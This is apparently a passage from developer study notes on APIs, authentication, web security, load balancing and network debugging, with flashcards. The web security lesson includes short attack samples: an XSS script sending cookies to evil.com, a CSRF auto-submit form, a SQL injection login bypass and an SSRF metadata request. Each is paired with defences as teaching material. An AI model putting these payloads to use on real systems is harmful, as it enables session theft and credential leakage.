- The N+1 problem: resolving `orders` for each of 50 users naively makes 50 database queries. Fix with batching (DataLoader) that collects the IDs and makes one query.
- Caching is harder: everything is usually a POST to `/graphql`, so CDN and HTTP caching do not work out of the box (persisted queries help).
- Abuse: a client can send a deeply nested, very expensive query. You need depth limits, complexity scoring, and timeouts.
- Errors often come back as HTTP 200 with an `errors` array, which complicates monitoring.

## Comparison

| | REST | gRPC | GraphQL |
|---|---|---|---|
| Model | Resources + HTTP verbs | Remote procedure calls | Typed graph queried by client |
| Payload | JSON (usually) | Protobuf (binary) | JSON |
| Transport | HTTP/1.1 or 2 | HTTP/2 | HTTP (usually POST) |
| Contract | Optional (OpenAPI) | Required (.proto) | Required (schema) |
| Browser support | Native | Needs gRPC-Web proxy | Native |
| HTTP caching | Excellent | None | Hard |
| Streaming | Via SSE/WebSockets | Built-in, bidirectional | Subscriptions |
| Best for | Public APIs, simple CRUD | Internal service-to-service | Client-driven UIs, aggregating backends |

A common real architecture: GraphQL or REST at the edge for clients (often a backend-for-frontend), gRPC between internal services.

## Pitfalls

- Calling any JSON-over-HTTP API "RESTful" while using `POST /getUser`.
- Changing protobuf field numbers, which silently corrupts data between old and new versions.
- Adopting GraphQL without guarding query cost or solving N+1.

### Interview angle

"REST vs gRPC vs GraphQL, which would you choose?" Answer by context: public API for third parties (REST), internal high-throughput calls (gRPC), mobile and web clients with different data needs (GraphQL). Follow-ups: pagination strategies, API versioning, and idempotency.

### Check yourself
- What are the core REST constraints? :: Client-server, stateless, cacheable, uniform interface, layered system (plus optional code-on-demand).
- Why is cursor pagination preferred over offset for feeds? :: It stays consistent when items are inserted or deleted and avoids scanning skipped rows on deep pages.
- How does protobuf stay backward compatible? :: Fields are identified by number; adding fields is safe, unknown fields are ignored, and numbers are never reused (mark removed ones reserved).
- What is the GraphQL N+1 problem and its fix? :: Per-item resolvers issue one query per parent item; batch them with a DataLoader into a single query.
- Why does gRPC need an L7 load balancer? :: It multiplexes calls over long-lived HTTP/2 connections, so L4 balancing pins all calls on a connection to one backend.

### Flashcards
- REST resource naming :: Plural nouns in URLs with HTTP verbs expressing the action, e.g. POST /orders.
- Offset vs cursor pagination :: Offset uses skip counts (simple, unstable, slow deep); cursor uses an opaque position marker (stable, efficient).
- gRPC :: RPC framework using protobuf over HTTP/2, with code generation, deadlines, and four streaming modes.
- gRPC call types :: Unary, server streaming, client streaming, bidirectional streaming.
- gRPC in browsers :: Not natively supported; requires gRPC-Web and a translating proxy.
- GraphQL over-fetching fix :: Client specifies exactly the fields it needs in one query.
- GraphQL abuse protection :: Query depth limits, complexity scoring, timeouts, and persisted (allowlisted) queries.

# Authentication: sessions, cookies, JWT, OAuth 2.0, OIDC, SSO
<!-- mins: 14 | tags: security, auth, cookies, jwt, oauth, oidc, sso -->

## The problem

HTTP is stateless, so every request must somehow prove who is making it. Two separate questions:

- Authentication (authN): who are you?
- Authorisation (authZ): what are you allowed to do?

This lesson covers how a login is remembered across requests, and how one service can let another act on a user's behalf.

## Server-side sessions with cookies

1. User submits username and password over HTTPS.
2. Server verifies, creates a session record in a store (Redis or a database): `sess_8f3a -> {user_id: 42, expires: ...}`.
3. Server responds with `Set-Cookie: sid=sess_8f3a; HttpOnly; Secure; SameSite=Lax; Path=/; Max-Age=86400`.
4. The browser automatically attaches `Cookie: sid=sess_8f3a` to later requests; the server looks up the session.

Pros: the cookie is an opaque random ID, revocation is instant (delete the record), and the session can hold any data. Cons: a lookup per request, and a shared session store is needed when you have many servers.

### Cookie attributes

| Attribute | Effect |
|---|---|
| `HttpOnly` | JavaScript cannot read the cookie; limits damage from XSS |
| `Secure` | Sent only over HTTPS |
| `SameSite=Strict` | Never sent on cross-site requests |
| `SameSite=Lax` | Sent on top-level cross-site navigations using GET, not on cross-site POSTs or sub-requests; browser default when unspecified (Chrome) |
| `SameSite=None` | Sent on all cross-site requests; requires `Secure` |
| `Domain`, `Path` | Scope of the cookie |
| `Max-Age` / `Expires` | Persistent cookie lifetime; without them it is a session cookie |

Also rotate the session ID at login, to prevent session fixation.

## JWT (JSON Web Token)

A JWT is a self-contained, signed token: `header.payload.signature`, each part Base64url-encoded.

```text
Header:   {"alg":"RS256","typ":"JWT","kid":"key-2026-01"}
Payload:  {"iss":"https://auth.example.com","sub":"42","aud":"orders-api",
           "exp":1765260000,"iat":1765259100,"scope":"orders:read"}
Signature: RS256 signature over base64url(header) + "." + base64url(payload)
```

The server verifies the signature and reads the claims without any database lookup. This makes JWTs attractive for stateless services and microservices.

- HS256: HMAC with a shared secret. Every verifier can also mint tokens.
- RS256 / ES256: the auth server signs with a private key; services verify with the public key (often fetched from a JWKS endpoint). Preferred when many services verify.

### JWT pitfalls

- Signed, not encrypted: anyone can Base64-decode the payload. Never put secrets or sensitive personal data in it.
- No easy revocation: a stolen token is valid until `exp`. Mitigate with short-lived access tokens (5 to 15 minutes) plus refresh tokens that can be revoked, or a denylist (which reintroduces state).
- `alg: none` and algorithm confusion: libraries that trust the header's `alg` can be tricked into skipping verification, or into verifying an HS256 token using the RS256 public key as the HMAC secret. Always pin the expected algorithm.
- Not validating `exp`, `iss`, and `aud`: a token issued for another service may be accepted.
- Storing in `localStorage`: readable by any XSS. An `HttpOnly` cookie is safer (then CSRF defences are needed).
- Size: JWTs sent on every request can be large.

Sessions vs JWT in one line: sessions are simple, revocable, and stateful; JWTs are stateless and easy to verify across services, but hard to revoke.

## OAuth 2.0: delegated authorisation

The problem: a photo-printing app wants to read your Google Photos. You should not give it your Google password. OAuth lets you grant a limited, revocable token instead.

Roles:

- Resource owner: you.
- Client: the printing app.
- Authorization server: Google's login and consent service; issues tokens.
- Resource server: the Google Photos API; accepts access tokens.

### Authorization code flow with PKCE

```text
1. Client creates code_verifier (random string) and
   code_challenge = BASE64URL(SHA256(code_verifier)).
2. Browser is redirected to the authorization server:
   GET /authorize?response_type=code&client_id=printapp
       &redirect_uri=https://printapp.com/cb&scope=photos.read
       &state=xyz123&code_challenge=...&code_challenge_method=S256
3. User logs in at Google and approves the requested scope.
4. Redirect back: https://printapp.com/cb?code=AUTH_CODE&state=xyz123
   Client checks state matches (prevents CSRF on the callback).
5. Client back-channel request:
   POST /token  code=AUTH_CODE, code_verifier=..., redirect_uri=...,
               (client_secret if it is a confidential server-side client)
6. Authorization server checks SHA256(code_verifier) == code_challenge,
   returns access_token (+ refresh_token, + id_token with OIDC).
7. Client calls the Photos API with Authorization: Bearer <access_token>.
```

Why the code exchange step: the access token never travels through the browser's URL (history, logs, referrers). Only a short-lived, one-time code does.

Why PKCE: mobile apps and single-page apps cannot keep a client secret. If an attacker intercepts the code (e.g. a malicious app registered for the same redirect scheme), they still cannot redeem it without the `code_verifier`, which never left the legitimate client. PKCE is now recommended for all clients.

Other flows:

- Client credentials: machine-to-machine, no user; a service authenticates with its own ID and secret.
- Device authorization: TVs and CLIs show a code you enter on your phone.
- Implicit flow (token directly in the URL) and password grant: deprecated.

Refresh tokens are long-lived and used only at the token endpoint to get new access tokens. Rotate them on use and revoke on logout.

## OpenID Connect (OIDC): authentication on top of OAuth

OAuth answers "may this app access the photos?", not "who is the user?". Using an access token as proof of identity is a known mistake.

OIDC adds identity: request scope `openid` (plus `profile`, `email`), and the token response includes an ID token, a JWT with claims like `sub` (stable user ID), `iss`, `aud` (your client ID), `exp`, and `nonce`. The client validates it and now knows who logged in. A `/userinfo` endpoint returns more profile data. "Sign in with Google" is OIDC.

## SSO

Single sign-on: log in once at an identity provider (IdP) such as Okta, Entra ID, or Google, and access many applications without logging in again.

How it works: each app redirects unauthenticated users to the IdP. The first time, the user logs in and the IdP sets its own session cookie. For the next app, the IdP sees that cookie and immediately redirects back with a fresh code or assertion. Each app then creates its own local session.

Protocols: OIDC (modern, JSON/JWT) and SAML 2.0 (older, XML assertions, common in enterprise).

## Pitfalls

- Confusing authentication with authorisation; using OAuth access tokens as login proof without OIDC.
- Skipping `state` (callback CSRF) or not validating `redirect_uri` exactly (open redirect leading to code theft).
- Long-lived JWTs without a revocation story.

### Interview angle

"Sessions vs JWT?", "walk me through OAuth", "what does PKCE protect against?", "how does SSO work?". For design rounds: an API gateway validates JWTs (signature, exp, aud) at the edge, services trust gateway-propagated identity or re-verify, and short access tokens are paired with revocable refresh tokens.

### Check yourself
- What do HttpOnly, Secure, and SameSite=Lax each do? :: HttpOnly blocks JavaScript access; Secure sends only over HTTPS; Lax withholds the cookie on cross-site subrequests and POSTs but allows top-level GET navigations.
- Why is a JWT hard to revoke, and how is this mitigated? :: Servers verify it statelessly until exp; use short-lived access tokens with revocable refresh tokens, or a denylist.
- What attack does PKCE prevent? :: Authorization code interception: a stolen code cannot be redeemed without the code_verifier held only by the legitimate client.
- What does OIDC add to OAuth 2.0? :: Authentication: an ID token (JWT) with the user's identity claims, plus the userinfo endpoint and openid scope.
- What is the purpose of the state parameter in OAuth? :: Ties the callback to the request the client started, preventing CSRF on the redirect endpoint.

### Flashcards
- Authentication vs authorisation :: AuthN establishes identity; authZ decides what that identity may do.
- JWT structure :: Base64url header.payload.signature; signed (integrity), not encrypted.
- HS256 vs RS256 :: HS256 uses a shared HMAC secret; RS256 signs with a private key and verifies with a public key.
- JWT algorithm confusion :: Attacker switches alg (to none, or RS256 to HS256) so a naive verifier accepts a forged token; always pin the algorithm.
- OAuth 2.0 roles :: Resource owner, client, authorization server, resource server.
- PKCE code_challenge :: BASE64URL(SHA256(code_verifier)), sent in the authorize request; verifier sent at token exchange.
- Client credentials flow :: OAuth flow for machine-to-machine access with no user involved.
- SSO mechanism :: Apps redirect to a shared IdP; the IdP's own session cookie lets later apps get tokens without re-login.

# Web security: SOP, CORS, CSRF, XSS, injection, SSRF, OWASP
<!-- mins: 15 | tags: security, cors, csrf, xss, sql-injection, ssrf, owasp -->

## The problem

A browser runs code from many websites at once and holds your cookies for all of them. Without rules, a malicious page could read your bank account page. Servers, meanwhile, take input from anyone on the internet. Most web vulnerabilities come down to one of two mistakes: trusting input, or trusting the browser to send only what you intended.

## Same-origin policy (SOP)

An origin is the triple (scheme, host, port). `https://app.com:443` and `https://api.app.com` are different origins; so are `http://app.com` and `https://app.com`.

SOP: a script from one origin can send many requests to another origin (form posts, image loads, fetch), but it cannot read the responses or access the other origin's DOM and storage. Note the subtlety: SOP restricts reading, not sending. That gap is why CSRF exists.

## CORS: controlled relaxation of SOP

Your frontend at `https://app.com` legitimately needs to read JSON from `https://api.app.com`. CORS lets the server opt in:

```text
Request:   Origin: https://app.com
Response:  Access-Control-Allow-Origin: https://app.com
```

Simple requests (GET, HEAD, or POST with form-like content types and no custom headers) are sent directly; the browser then decides whether JavaScript may read the response.

Other requests (PUT, DELETE, `Content-Type: application/json`, or custom headers like `Authorization`) trigger a preflight:

```text
OPTIONS /orders
Origin: https://app.com
Access-Control-Request-Method: DELETE
Access-Control-Request-Headers: authorization

204 No Content
Access-Control-Allow-Origin: https://app.com
Access-Control-Allow-Methods: GET, POST, DELETE
Access-Control-Allow-Headers: authorization
Access-Control-Max-Age: 600
```

Only if the preflight passes does the browser send the real request. For requests with cookies, the server must send `Access-Control-Allow-Credentials: true`, and `Access-Control-Allow-Origin` cannot be `*`.

Key insight: CORS is enforced by browsers to protect users. It is not a server-side access control; curl and attacker servers ignore it. Reflecting any `Origin` back with credentials allowed is a serious misconfiguration.

## CSRF (cross-site request forgery)

The attacker's page makes your browser send a state-changing request to a site where you are logged in; the browser attaches your cookies automatically.

```text
<form action="https://bank.com/transfer" method="POST">
  <input name="to" value="attacker"><input name="amount" value="10000">
</form>
<script>document.forms[0].submit()</script>
```

The attacker cannot read the response, but the transfer happens. Defences:

- SameSite cookies (Lax or Strict): the session cookie is not sent on cross-site POSTs. The main modern defence.
- CSRF tokens: a random per-session token embedded in forms and checked by the server; the attacker's page cannot read it (SOP). Double-submit cookie is a stateless variant.
- Verify the `Origin` or `Referer` header on state-changing requests.
- Never change state with GET.

APIs authenticated only by an `Authorization` header (not cookies) are not CSRF-prone, because browsers do not attach that header automatically.

## XSS (cross-site scripting)

The attacker gets their JavaScript to run in your site's origin. It can then read the DOM, act as the user, and steal tokens not protected by HttpOnly.

- Stored XSS: malicious script saved in the database (a comment like `<script>fetch('https://evil.com?c='+document.cookie)</script>`) and served to every viewer.
- Reflected XSS: script in a URL parameter echoed into the page, e.g. `/search?q=<script>...</script>`, delivered via a crafted link.
- DOM-based XSS: purely client-side; JavaScript takes data from `location.hash` or similar and writes it into `innerHTML`.

Defences:

- Contextual output encoding: escape for the context (HTML body, attribute, JavaScript, URL). Modern frameworks (React, Angular) escape by default; risky escape hatches like `dangerouslySetInnerHTML` bypass that.
- Sanitise any HTML you must allow, with a vetted library (DOMPurify).
- Content Security Policy: `Content-Security-Policy: script-src 'self'` blocks inline and third-party scripts, limiting damage.
- HttpOnly cookies so scripts cannot steal the session.

## SQL injection

User input is concatenated into a query and changes its structure:

```sql
-- code: "SELECT * FROM users WHERE name = '" + name + "' AND pw = '" + pw + "'"
-- input name: admin' --
SELECT * FROM users WHERE name = 'admin' --' AND pw = '...'
-- everything after -- is a comment: logged in as admin without a password
```

Fix: parameterised queries (prepared statements), where the query structure is fixed and input is sent separately as data:

```python
cursor.execute("SELECT * FROM users WHERE name = %s", (name,))  # driver sends name as a value, never as SQL
```

Also: least-privilege database accounts, allowlists for identifiers that cannot be parameterised (column names in ORDER BY). The same idea applies to command injection, LDAP injection, and NoSQL injection.

## SSRF (server-side request forgery)

A feature fetches a URL supplied by the user (link previews, webhooks, "import from URL"). The attacker supplies an internal URL instead:

```text
POST /preview  {"url": "http://169.254.169.254/latest/meta-data/iam/security-credentials/"}
```

The server, which sits inside the network, fetches cloud metadata and leaks credentials. This was the core of the 2019 Capital One breach.

Defences: allowlist destinations where possible; resolve DNS and block private, loopback, and link-local ranges, checking the resolved IP at connect time (to defeat DNS rebinding); disable redirects or re-check them; use IMDSv2 on AWS (requires a session token header); run fetchers in an isolated network segment.

## Clickjacking

The attacker loads your site in an invisible iframe over a decoy button; the user's click lands on your "Delete account" button. Defence: forbid framing with `Content-Security-Policy: frame-ancestors 'none'` (or `'self'`) or the older `X-Frame-Options: DENY`.

## Rate limiting and DDoS basics

Rate limiting protects against brute-force logins, scraping, and overload. Common algorithms: token bucket (allows bursts up to bucket size, refills at a steady rate), leaky bucket, fixed window, and sliding window. Key by user, API key, or IP; return 429 with `Retry-After`. In a fleet, keep counters in a shared store like Redis.

DDoS types:

- Volumetric: flood bandwidth (often via UDP amplification, e.g. DNS or memcached reflection).
- Protocol: exhaust state tables (SYN floods).
- Application layer (L7): expensive-looking legitimate requests (search, login).

Mitigations: absorb with anycast CDN or scrubbing services (Cloudflare, AWS Shield), SYN cookies, WAF rules and bot detection, rate limits, caching, and autoscaling with sensible caps.

## OWASP Top 10

The standard awareness list of web application risk categories. The 2021 edition, still widely quoted in interviews:

1. Broken Access Control (e.g. IDOR: changing `/orders/981` to `/orders/982` shows someone else's order)
2. Cryptographic Failures
3. Injection (SQL, command, and XSS)
4. Insecure Design
5. Security Misconfiguration
6. Vulnerable and Outdated Components
7. Identification and Authentication Failures
8. Software and Data Integrity Failures
9. Security Logging and Monitoring Failures
10. Server-Side Request Forgery

The 2025 edition keeps Broken Access Control at number 1 (now absorbing SSRF), moves Security Misconfiguration to 2, and adds Software Supply Chain Failures (3) and Mishandling of Exceptional Conditions (10).

## Pitfalls

- "We enabled CORS, so the API is protected." CORS restricts browsers reading responses; it is not authentication.
- Relying on input blacklists instead of parameterisation and output encoding.
- Hiding IDs instead of checking authorisation on every object access.

### Interview angle

Expect "explain CORS and preflight", "CSRF vs XSS", "how do you prevent SQL injection?", and in design rounds "how would you protect this API?" (TLS, authN at gateway, per-object authZ checks, input validation, rate limiting, WAF, logging). Distinguish clearly: XSS runs attacker code in your origin; CSRF abuses the victim's cookies from another origin without reading anything.

### Check yourself
- What does the same-origin policy actually restrict? :: Reading responses and accessing DOM or storage of another origin; it does not stop sending cross-origin requests.
- What triggers a CORS preflight? :: Non-simple requests: methods other than GET/HEAD/POST, non-form content types such as application/json, or custom headers like Authorization.
- How do SameSite cookies stop CSRF? :: The browser omits the session cookie on cross-site POSTs and subrequests, so the forged request arrives unauthenticated.
- What is the definitive fix for SQL injection? :: Parameterised queries (prepared statements), so input is always treated as data, never as SQL.
- Why is SSRF dangerous in the cloud? :: The server can reach internal services and the metadata endpoint (169.254.169.254) that may hand out credentials.

### Flashcards
- Origin :: The combination of scheme, host, and port.
- CORS credentials rule :: With Access-Control-Allow-Credentials: true, Access-Control-Allow-Origin must be an explicit origin, not *.
- CSRF :: Attacker site makes the victim's browser send an authenticated state-changing request using its automatically attached cookies.
- Three XSS types :: Stored (persisted payload), reflected (payload in the request echoed back), DOM-based (client-side JS writes untrusted data into the DOM).
- Content Security Policy :: Response header restricting where scripts and other resources may load from; mitigates XSS.
- Clickjacking defence :: CSP frame-ancestors (or X-Frame-Options: DENY) to forbid framing.
- IDOR :: Insecure direct object reference: accessing another user's object by changing an ID because authorisation is not checked.
- Token bucket :: Rate limiter where tokens refill at a fixed rate and each request spends one; allows bursts up to bucket capacity.

# Load balancers, proxies, API gateways, and CDNs
<!-- mins: 12 | tags: networks, load-balancing, proxy, api-gateway, cdn, system-design -->

## The problem

One server cannot handle millions of users and will eventually fail. You run many servers, but clients should see one stable address. Something in the middle must spread traffic, skip dead servers, and often handle cross-cutting work like TLS and auth. That middle tier is made of load balancers, proxies, gateways, and CDNs.

## Forward proxy vs reverse proxy

Both are intermediaries that receive requests and make them on someone's behalf. The difference is whom they serve.

```text
Forward proxy (serves clients):
  [Client A]\
  [Client B]-->[Forward proxy]--> Internet --> any server
  [Client C]/
  Server sees the proxy's IP, not the clients'.

Reverse proxy (serves servers):
  any client --> Internet --> [Reverse proxy]-->[App server 1]
                                             \->[App server 2]
  Client sees the proxy's address, not the servers'.
```

Forward proxy uses: corporate egress filtering and logging, caching, bypassing geo restrictions, anonymity. The client is configured to use it.

Reverse proxy uses: load balancing, TLS termination, caching, compression, request buffering (shielding app servers from slow clients), hiding internal topology, and serving static files. Examples: Nginx, HAProxy, Envoy, Traefik. The client usually has no idea it exists.

## Load balancers: L4 vs L7

### L4 (transport layer)

Sees only IPs, ports, and protocol. It picks a backend when a connection starts and forwards all packets of that connection there, without looking at the content.

- Very fast, low overhead, protocol-agnostic (works for databases, MQTT, gaming over UDP).
- Can pass TLS through untouched (the backend terminates it).
- Implementations: NAT-based, or direct server return where responses bypass the balancer. Examples: AWS NLB, Linux IPVS, Google Maglev.
- Cannot route by URL, cannot see HTTP errors, and balances connections, not requests. One long-lived HTTP/2 or gRPC connection sticks to one backend.

### L7 (application layer)

Terminates the client connection, parses HTTP, then opens (or reuses) its own connection to a backend.

- Routes by host, path, header, cookie, or method: `/api/*` to the API pool, `/static/*` to a cache.
- Balances per request, so it handles HTTP/2 and gRPC correctly.
- Can terminate TLS, retry idempotent requests on another backend, inject headers (`X-Forwarded-For`, request IDs), compress, and enforce rate limits.
- Costs more CPU and adds a little latency; it must hold certificates. Examples: AWS ALB, Nginx, Envoy, HAProxy in HTTP mode.

Since the backend sees the L7 balancer's IP, the original client IP is passed in `X-Forwarded-For` (or the standard `Forwarded` header, or the PROXY protocol for L4).

## Balancing algorithms

| Algorithm | Idea | Good for |
|---|---|---|
| Round robin | Next backend in turn | Similar servers, uniform requests |
| Weighted round robin | Proportional to capacity | Mixed instance sizes, canary releases |
| Least connections | Backend with fewest active connections | Long or variable request durations |
| Least response time / power of two choices | Pick two at random, take the less loaded | Large fleets, avoids herding |
| IP hash | Hash client IP to a backend | Crude stickiness |
| Consistent hashing | Hash a key onto a ring | Caches and shards, minimal remapping when servers change |

## Health checks and stickiness

Active health checks probe each backend (`GET /healthz` every few seconds) and remove it after N failures. Passive checks watch real traffic for errors and timeouts (outlier detection). A good health endpoint checks the app can actually serve, without failing just because a shared dependency hiccups (or every backend gets ejected at once).

Sticky sessions pin a user to one backend via a cookie. This is needed for in-memory sessions or WebSockets but causes uneven load and lost sessions on failure. Prefer stateless servers with a shared session store.

Connection draining: when removing a backend (deploys, scale-in), stop sending new requests but let in-flight ones finish.

## Avoiding the balancer as a single point of failure

- Run balancers in pairs with a floating virtual IP that moves on failure (VRRP, keepalived, gratuitous ARP).
- Use several balancer IPs behind DNS, or anycast the same IP from many locations.
- Managed cloud balancers are already distributed fleets behind the scenes.

A typical large-scale stack: GeoDNS or anycast picks a region; an L4 tier spreads traffic across an L7 tier; L7 routes to services.

## API gateway

An API gateway is a reverse proxy specialised for APIs, usually at the edge of a microservice system. On top of routing, it centralises:

- Authentication (validating JWTs or API keys) and coarse authorisation.
- Rate limiting and quotas per client.
- Request and response transformation, protocol translation (REST to gRPC).
- Aggregation: one client call fans out to several services.
- Observability: logging, metrics, tracing headers.

Examples: Kong, AWS API Gateway, Apigee, Envoy-based gateways. A backend-for-frontend (BFF) is a gateway tailored to one client type (mobile vs web). Risk: putting business logic in the gateway turns it into a bottleneck owned by everyone.

## CDN internals

A CDN is a globally distributed fleet of reverse proxies with caches, in points of presence (PoPs) close to users.

1. Steering: the user reaches a nearby PoP via anycast (the same IP announced from every PoP, BGP delivers to the nearest) or via DNS returning a nearby PoP's IP.
2. Edge: TLS terminates at the PoP, which is close, so handshakes are cheap. On a cache hit, the response is served immediately.
3. On a miss, the edge asks a regional tier (origin shield) and only then the origin, collapsing simultaneous misses for the same object into one origin request (request coalescing).
4. Dynamic content benefits too: the edge keeps warm, persistent connections to the origin over optimised routes, avoiding fresh TCP and TLS handshakes over long distances.
5. Extras: DDoS absorption, WAF, image optimisation, and edge compute (running code at the PoP).

## Worked example: why a CDN cuts latency

User in Chennai, origin in Virginia, RTT about 230 ms. A cold HTTPS fetch needs TCP + TLS + request = 3 RTTs, about 690 ms. With a Chennai PoP at 10 ms RTT and a cache hit: 3 x 10 = 30 ms. Even on a miss, the edge-to-origin connection is already warm, so the user pays roughly 30 ms + 230 ms.

## Pitfalls

- Using an L4 balancer for gRPC and finding one backend at 100% while others idle.
- Trusting `X-Forwarded-For` from the internet; only trust it from your own proxies.
- Health checks that call the database, ejecting every backend when the database blips.

### Interview angle

System design rounds always include this tier. Be ready for "L4 vs L7?", "reverse proxy vs API gateway?", "how does the load balancer know a server is down?", "how do you avoid a single point of failure?", and "how does a CDN decide which PoP serves me?".

### Check yourself
- What is the core difference between a forward and a reverse proxy? :: A forward proxy acts for clients (servers see the proxy); a reverse proxy acts for servers (clients see the proxy).
- When would you choose an L4 over an L7 load balancer? :: For raw speed, non-HTTP protocols, or TLS passthrough when you do not need content-based routing.
- How does a backend learn the real client IP behind an L7 balancer? :: From the X-Forwarded-For (or Forwarded) header the balancer adds, or the PROXY protocol for L4.
- What does an API gateway add beyond a reverse proxy? :: API concerns: authentication, rate limiting and quotas, request transformation, aggregation, and API analytics.
- How does anycast route users to the nearest CDN PoP? :: Every PoP announces the same IP via BGP, so the internet's routing delivers packets to the topologically closest one.

### Flashcards
- L4 load balancer :: Balances by IP/port per connection without inspecting content; fast and protocol-agnostic.
- L7 load balancer :: Parses HTTP and routes per request by path, host, headers, or cookies; can terminate TLS and retry.
- Least connections :: Sends new work to the backend with the fewest active connections.
- Sticky sessions :: Pinning a client to one backend, usually via a cookie; simplifies state but unbalances load.
- Connection draining :: Stop routing new requests to a backend being removed while letting in-flight requests finish.
- Anycast :: One IP announced from many locations; BGP delivers each client to the nearest instance.
- Request coalescing :: A cache merges simultaneous misses for the same object into a single origin fetch.
- Backend-for-frontend :: An API gateway layer tailored to one client type, such as mobile or web.

# Network troubleshooting tools and performance basics
<!-- mins: 12 | tags: networks, debugging, ping, traceroute, dig, curl, tcpdump, latency -->

## The problem

"The site is slow" or "the service can't connect" are vague. Good engineers narrow the failure layer by layer: is it DNS, routing, the TCP connection, TLS, or the application? Each tool below answers one of those questions.

## Latency, bandwidth, throughput

Analogy: a water pipe. Bandwidth is the width of the pipe (maximum rate). Latency is the length of the pipe (how long a drop takes to get through). Throughput is how much water actually arrives per second.

- Bandwidth: maximum data rate of a link, e.g. 1 Gbps.
- Latency: time for a bit to travel from sender to receiver. Components: propagation (distance at roughly 200,000 km/s in fibre), transmission (packet size / bandwidth), queuing (waiting in router buffers), and processing.
- RTT: round-trip time, there and back. Every handshake costs at least one RTT.
- Throughput: achieved data rate, limited by the bottleneck link, TCP windows (window / RTT), loss, and server speed.

Worked example: Mumbai to London is about 7,200 km by great circle; fibre routes are longer. Propagation alone is at least 36 ms one way, 72 ms RTT, and real RTTs are around 110 to 130 ms. No amount of bandwidth reduces that; only moving data closer (CDNs, regional deployments) or cutting round trips (connection reuse, HTTP/3) does.

For small API calls latency dominates; for large downloads bandwidth dominates. A 10 KB response over 1 Gbps takes about 0.08 ms to transmit, but 100 ms to cross the world.

## ping

```bash
ping -c 4 example.com
# 64 bytes from 93.184.216.34: icmp_seq=1 ttl=56 time=12.3 ms
```

Sends ICMP echo requests. Tells you: name resolves, host is reachable at the IP layer, RTT, jitter, and packet loss. No reply does not prove the host is down: many firewalls and cloud security groups block ICMP.

## traceroute / tracert / mtr

```bash
traceroute example.com      # Linux/macOS: UDP probes by default
tracert example.com         # Windows: ICMP probes
mtr example.com             # continuous traceroute with per-hop loss stats
```

Sends probes with TTL 1, 2, 3, and so on; each router that drops a probe reports back with ICMP Time Exceeded. Shows the path and where latency jumps. `* * *` lines mean a hop did not reply, often harmless rate limiting. Loss at one middle hop that does not continue to later hops is usually just that router deprioritising ICMP, not real loss.

## dig and nslookup

```bash
dig example.com A +short           # just the answer
dig @8.8.8.8 example.com AAAA      # ask a specific resolver
dig example.com +trace             # walk root -> TLD -> authoritative yourself
dig -x 93.184.216.34               # reverse lookup (PTR)
nslookup example.com               # simpler, available on Windows
```

Use it to check whether DNS returns the expected IP, the remaining TTL, whether a change has propagated to different resolvers, and NXDOMAIN vs SERVFAIL.

## curl -v and timing

```bash
curl -v https://api.example.com/health
#  * Trying 93.184.216.34:443...           DNS done, TCP connecting
#  * Connected to api.example.com
#  * SSL connection using TLSv1.3 ...      TLS done
#  > GET /health HTTP/2                    request headers
#  < HTTP/2 200                            response headers
```

Break down where time goes:

```bash
curl -o /dev/null -s -w "dns=%{time_namelookup} tcp=%{time_connect} tls=%{time_appconnect} ttfb=%{time_starttransfer} total=%{time_total}\n" https://api.example.com/
# dns=0.012 tcp=0.045 tls=0.081 ttfb=0.920 total=0.925
```

Values are cumulative from the start. Here TLS completes at 81 ms but the first byte arrives at 920 ms: the server spent about 840 ms. The problem is in the application, not the network.

Related: `curl -I` (headers only), `curl --resolve host:443:IP` (bypass DNS to test a specific backend), `openssl s_client -connect host:443 -servername host` (inspect certificates and TLS), and `nc -zv host 5432` (is a TCP port open?).

## netstat / ss / lsof

```bash
ss -tlnp                       # listening TCP sockets with owning process
ss -tan state time-wait | wc -l   # count TIME_WAIT sockets
ss -s                          # summary by state
lsof -i :8080                  # which process holds port 8080
netstat -ano                   # Windows: connections with PIDs
```

Answers: is my service actually listening, and on which address? (`127.0.0.1:8080` is unreachable from other machines; `0.0.0.0:8080` listens on all interfaces.) Are connections piling up in TIME_WAIT or CLOSE_WAIT?

## tcpdump and Wireshark

```bash
sudo tcpdump -i any -nn port 443 and host 10.0.0.5
sudo tcpdump -i eth0 -w capture.pcap      # save for Wireshark
```

The ground truth: every packet on the wire. Use it to see whether SYNs get SYN-ACKs, whether there are retransmissions or RSTs, and what DNS really returned. Wireshark gives a GUI with protocol decoding, "follow TCP stream", and retransmission and RTT analysis. TLS payloads stay encrypted unless you export session keys (SSLKEYLOGFILE).

## A systematic playbook: "service A cannot reach service B"

1. DNS: `dig B` returns the right IP?
2. Reachability: `ping` or `traceroute` (remember ICMP may be blocked).
3. Port: `nc -zv B 443`. "Connection refused" means the host answered with RST, so nothing is listening. A timeout means packets are being dropped: firewall, security group, or routing.
4. TLS: `openssl s_client` for certificate, hostname, or expiry errors.
5. HTTP: `curl -v` for status codes and headers; check the proxy's 502 vs 504.
6. Server: `ss -tlnp` to confirm listening address; check logs.
7. Still unclear: `tcpdump` on both ends to see where packets stop.

## Pitfalls

- Concluding a host is down because ping fails.
- Confusing "connection refused" (fast RST, nothing listening) with "connection timed out" (silently dropped by a firewall).
- Binding a server to 127.0.0.1 inside a container and wondering why nothing outside can connect.
- Blaming bandwidth when the problem is RTT or round-trip count.

### Interview angle

Asked as debugging scenarios: "users in Asia say the site is slow", "a service intermittently times out", "how do you check if a port is open?". Walk through the layers with the right tool for each, and use curl timing to separate network time from server time.

### Check yourself
- What is the difference between bandwidth, latency, and throughput? :: Bandwidth is maximum capacity, latency is travel time per bit, throughput is the rate actually achieved.
- What does "connection refused" vs "connection timed out" tell you? :: Refused: the host replied with RST, nothing listening on that port. Timed out: packets dropped, usually by a firewall or routing issue.
- How do you tell whether slowness is network or server from curl output? :: Compare time_appconnect (connection and TLS done) with time_starttransfer (first byte); a large gap is server processing time.
- Why might a server listening on 127.0.0.1:8080 be unreachable from other hosts? :: Loopback only accepts local connections; it must bind to 0.0.0.0 or a real interface address.
- Which command shows listening TCP sockets with their processes on Linux? :: `ss -tlnp` (or `netstat -tlnp`, `lsof -i`).

### Flashcards
- Four components of latency :: Propagation, transmission, queuing, processing.
- RTT :: Round-trip time: time for a packet to reach the destination and the reply to return.
- What ping uses :: ICMP echo request and echo reply.
- dig +trace :: Performs the full iterative DNS resolution from the root, showing each referral.
- curl timing variables :: time_namelookup, time_connect, time_appconnect, time_starttransfer, time_total (cumulative).
- tcpdump :: Command-line packet capture; writes pcap files that Wireshark can analyse.
- openssl s_client :: Opens a TLS connection and shows the certificate chain and negotiated parameters.
- nc -zv host port :: Quick check whether a TCP port accepts connections.

# Networks interview rapid-fire
<!-- mins: 10 | tags: networks, interview, revision -->

